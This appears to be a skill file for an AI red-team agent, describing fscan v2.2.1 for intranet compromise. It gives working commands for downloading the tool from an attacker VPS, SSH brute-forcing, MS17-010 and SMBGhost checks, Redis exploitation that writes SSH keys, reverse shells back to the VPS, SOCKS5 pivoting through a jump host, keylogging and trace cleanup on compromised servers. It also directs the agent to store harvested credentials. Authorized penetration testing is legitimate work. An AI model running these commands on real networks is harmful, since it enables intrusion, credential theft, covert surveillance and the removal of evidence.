---
name: fscan-intranet
description: fscan v2.2.1 intranet comprehensive scanning: liveness probing, port/service identification, 28 categories of weak-credential brute-force, unauthorized access and high-risk vulnerabilities (MS17-010/SMBGhost), Redis exploitation and a SOCKS5 tunnel
whenToUse: After entering the intranet (jump host/WebShell/socks5 tunnel), quickly roll out the asset surface, find weak credentials and unauthorized access, and turn reachability into actionable targets
role: internal
enabled: true
---

# fscan (intranet comprehensive scanning with weak credentials/vulnerabilities)

`fscan` = **breadth-first intranet census**: throw a C-segment at it and within minutes you get live hosts, open ports, service fingerprints, web titles,
weak credentials, unauthorized access and high-risk vulnerabilities. It is **noisy**, so it only suits intranets (use the external scanning skills for internet targets).

## Division of labor with gogo

| | fscan | gogo |
| --- | --- | --- |
| Positioning | Comprehensive census + brute-force + exploitation | High-performance mapping + fingerprints + information extraction |
| Noise | High (600 threads by default + brute-force + POC) | Controllable (`--opsec`, self-tuned threads/timeouts) |
| Which first | Clear targets, need weak credentials and vulnerabilities fast | Large segments where the surface must be laid out first and fingerprints/titles are wanted |

**Recommended order**: `gogo` first to lay out the surface and get an asset inventory → then `fscan` for targeted brute-force and vulnerability work on confirmed live targets.

## Binary

```
Local : $DSH_HOME/redteam/toolkit/fscan/fscan          (v2.2.1, with local plugins)
        $DSH_HOME/redteam/toolkit/fscan/fscan_windows_x64.exe
        $DSH_HOME/redteam/toolkit/fscan/fscan_linux_arm64
VPS   : http://<你的VPS_IP>:9100/fscan                     (the payload directory of skill vps-reverse-shell)
```

The install script only downloads the linux/amd64 `fscan`. The Windows and ARM files must be supplied yourself; on the current platform only the main file above is used.

> **Placeholder convention**: `<你的VPS_IP>` = `<YOUR_VPS_IP>`, `<你的dnslog域名>` = `<your-dnslog-domain>`, `<段>` = `<segment>`. These are literal placeholders left in Chinese on purpose — substitute real values.

**Getting it onto the jump host/target** (intranet scanning must run from a position that can reach the intranet):

```bash
# Download directly on the jump host (start the payload service on the VPS: ~/.dsh/redteam/toolkit/vps/vps.sh serve 9100)
curl -o fscan http://<你的VPS_IP>:9100/fscan && chmod +x fscan
# Or upload it from this machine through a shell
```

## Discipline (read this first)

1. **Scope**: only use segments from the authorized list; use `-eh/-ehf` to explicitly exclude office networks, printers, ICS, and cloud metadata (169.254.169.254).
2. **Do not knock devices over**: the default `-t 600` is dangerous for legacy devices/ICS. On an intranet start with `-t 100 -time 3` and raise it only once the devices hold up.
3. **No brute-force first, then brute-force**: the first round is `-nobr -nopoc`, asset surface only; once the target's importance and authorization are confirmed, open it up in a second round.
4. **Avoid honeypots/IDS**: throttle with `-rate`, cap with `-maxpkts`; administrators may be watching.
5. **DNSLog exfiltration**: `-dns -domain <你的dnslog域名>`; do not use a public DNSLog to carry sensitive data.

## Standard operating procedure (SOP)

```bash
# 0) Confirm where you are and what you can reach
ip a; ip route

# 1) Liveness census (fastest; scope out the live hosts first)
./fscan -h 10.0.0.0/24 -m icmp -o alive.txt -nocolor

# 2) Asset surface (no brute-force, no POC; quietest)
./fscan -h 10.0.0.0/24 -np -nobr -nopoc -t 100 -time 3 -o assets.txt

# 3) Web first: hand the web ports in assets.txt to the screenshot/fingerprint step
./fscan -h 10.0.0.0/24 -p 80,443,8080,8000,8888,9000,7001,9090 -nobr -nopoc -nocolor

# 4) Targeted brute-force (after authorization is confirmed)
./fscan -h 10.0.0.5 -m ssh -user root -pwdf /tmp/pass.txt -t 5

# 5) High-risk vulnerabilities and unauthorized access
./fscan -h 10.0.0.0/24 -m ms17010,smbghost -nobr
./fscan -h 10.0.0.0/24 -p 6379,27017,9200,11211,2181 -nobr -nopoc
```

## Parameter quick reference (measured against v2.2.1 `-help`)

**Targets**
```
-h  <IP|CIDR|file|domain>  target (accepts IP-segment files too)
-hf <file>                 host file        -eh/-ehf  exclude hosts/exclude file
-u  <URL>  -uf <file>     single URL / URL file     -domain <domain>
```

**Ports and liveness**
```
-p  21,22,80,443,3306,6379,10000-10100    ports (~150 common ports built in by default)
-pf <file>  port file        -ep exclude ports
-np         disable ping probing (scan ports only; fast)      -ao  liveness probing only
-nsp        disable segment pre-screening (speeds up large segments)          -ntp disable supplementary TCP probing
```

**Modes**
```
-m all        default full flow (including brute-force + POC)
-m icmp       liveness only
-m <plugin>   run only the given service plugin, e.g. -m ssh / -m redis / -m smb2 / -m ms17010 / -m netbios
-nobr         disable brute-force   -nopoc disable POC   -noredis disable Redis exploitation
```

**Concurrency and throttling** (key to OPSEC)
```
-t 600       port-scan threads        -time 3   port timeout (seconds)
-mt 20       module threads            -wt 5     Web timeout
-gt 0        global timeout (seconds)  -retry 3  retry count
-rate 0      max packets per minute (0=unlimited)   -maxpkts 0  total packet cap
-num 20      POC concurrency           -icmp-rate 0.1  ICMP rate
```

**Credentials (brute-force)**
```
-user/-pwd      a single account/password pair          -userf/-pwdf  wordlist files
-upf            username:password pair file              -usera/-pwda  append several (comma/space separated)
-hash/-hashf    NTLM hash spraying                       -sshkey       log in with a private key
```

**Exploitation (use it once you have it; mind the authorization boundary)**
```
-rf <pubkey>       Redis write public key (write authorized_keys to get SSH)
-rs                Redis Shell        -rwc/-rwf/-rwp  Redis write content/file/path
-rsh <ip:port>     call back a shell to the given address (with skill vps-reverse-shell)
-sc <shellcode>    MS17-010 ShellCode
-local <plugin>    local plugins: systeminfo / keylogger / cleaner etc. (run on the jump host)
-start-socks5 1080 start a SOCKS5 service on the jump host to expose the intranet to this machine
-fsh-port 4444     bind-shell service port
```

**Proxies (core usage after a tunnel is up)**
```
-socks5 127.0.0.1:1080                 use SOCKS5 (suo5 / ssh -D / frp all work)
-socks5 socks5://user:pass@127.0.0.1:1080
-proxy http://127.0.0.1:8080           use an HTTP proxy
```

**Output**
```
-o result.txt    output file        -f txt|json|csv   format
-no              do not save results      -silent  silent     -nocolor/-nopg  disable colors/progress bar
-lang zh|en      language            -log "base,info,success"   log level
-dns             record DNS logs (with -domain, for exfiltration detection)
-perf            output performance statistics JSON
```

## Key scenarios

### 1. Scanning an intranet through a tunnel (most common)

```bash
# Prerequisite: a socks5 exists (skill suo5-tunnel, or ssh -D in vps-reverse-shell)
# Empirically verified: fscan -socks5 really pushes traffic into the tunnel
./fscan -h 10.0.0.0/24 -p 22,80,445,3306,6379 -np -nobr -nopoc \
        -socks5 127.0.0.1:1080 -t 50 -time 5 -o intranet.txt
```

Note: when going through a proxy do not open too many threads (the tunnel itself is the bottleneck); around `-t 50` is enough.

### 2. Opening a tunnel on the jump host for this machine to use

Run on the jump host (expose the intranet 10-segment on the VPS's port 9100, then forward it back to local via ssh):

```bash
./fscan -start-socks5 1080      # makes pivot-host:1080 a SOCKS5 listener
# Reverse tunnel on the VPS: ssh -R 9200:127.0.0.1:1080 ubuntu@<你的VPS_IP>
# This machine: ssh -L 1080:127.0.0.1:9200 ubuntu@<你的VPS_IP>
# Afterwards every tool can use -socks5 127.0.0.1:1080
```

### 3. Take Redis and get privileges directly

```bash
./fscan -h 10.0.0.5 -p 6379 -m redis -rf ~/.ssh/id_rsa.pub     # write the public key → ssh in
./fscan -h 10.0.0.5 -p 6379 -rs                                  # Redis Shell
./fscan -h 10.0.0.5 -p 6379 -rsh <你的VPS_IP>:9000              # call back to the VPS listener
```

### 4. After landing on a server

```bash
./fscan -local systeminfo        # system info, environment variables, domain controller, NICs
./fscan -local keylogger         # keylogging (specify output with -keylog-output)
./fscan -local cleaner           # trace cleanup
```

## Persisting results (mandatory)

fscan's txt output is sectioned; parse it and store each record:

```bash
# Every live host
redteam_asset_add  { engagement, ip, source: "fscan", tags: ["internal"] }
# Every open port/service
redteam_asset_add  { engagement, ip, port, service, banner }   # or relate with asset_link
# Credentials and access from brute-force/unauthorized success
redteam_credential_add { engagement, host, username, secret_type, secret_ref: "runs/fscan-<段>.txt" }
redteam_access_add     { engagement, host, username, method: "ssh", privilege, session_ref }
# Confirmed vulnerabilities (must be paired with http_evidence or equivalent evidence)
redteam_vuln_add   { engagement, target, name: "Redis 未授权访问", severity: "high", evidence_ref }   # "Redis 未授权访问" = "Redis unauthorized access"
```

**Discipline**: the file written by `-o` is evidence — copy it back to `runs/`; do not count a glance at the terminal as done.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Scans stall/extremely slow | Drop `-np`, lower `-t`, raise `-time`; for large segments scope live hosts with `-m icmp` first |
| Everything looks falsely open | A firewall/load balancer in between answers SYN-ACK; raise `-time` and re-check with `-retry` |
| ICMP fails | Requires root/`CAP_NET_RAW`; use `sudo ./fscan -m icmp`, or switch to `-np` and scan ports only |
| Brute-force got things locked | Try a small amount first with `-usera` and confirm there is no lockout policy (domain accounts are especially dangerous) |
| Garbled Chinese | `-lang en` or `export LANG=zh_CN.UTF-8` |
| Want it quieter | `-nobr -nopoc -nocolor -nopg -t 50 -rate 6000`, plus `-silent` if necessary |

## Related skills

- `gogo-intranet`: lay out the surface with it first
- `suo5-tunnel`: WebShell → SOCKS5, giving fscan its `-socks5` entry point
- `vps-reverse-shell`: the landing point for `-rsh` and payload delivery
- `webshell-toolkit`: managing a WebShell once obtained
